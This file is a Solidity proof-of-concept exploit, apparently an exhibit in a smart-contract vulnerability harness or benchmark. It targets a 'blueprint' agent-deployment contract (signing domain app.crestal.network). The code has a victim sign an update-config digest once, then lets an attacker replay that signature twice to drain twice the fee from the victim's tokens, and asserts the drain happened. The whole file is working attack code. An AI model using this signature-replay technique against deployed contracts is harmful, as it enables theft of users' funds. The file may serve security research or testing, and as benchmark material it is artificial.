// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L08_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;
    address victim;
    address attacker;
    bytes32 projId;
    bytes32 reqId;
    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "https://example.com";
    string constant UPDATED_CONFIG = "updatedConfig";
    string constant SIGNING_DOMAIN = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);
        projId = bytes32(uint256(1));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupVictimProject();
        _attack();
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictimProject() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projId, BASE64_PROPOSAL, dummyAddress, SERVER_URL, address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projId, reqId);
    }

    function _attack() private {
        bytes memory sig = _signUpdate();
        uint256 balBefore = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, UPDATED_CONFIG, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, UPDATED_CONFIG, sig
        );
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 2 * COST, "victim not drained by replay");
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, UPDATED_CONFIG, SIGNING_DOMAIN);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
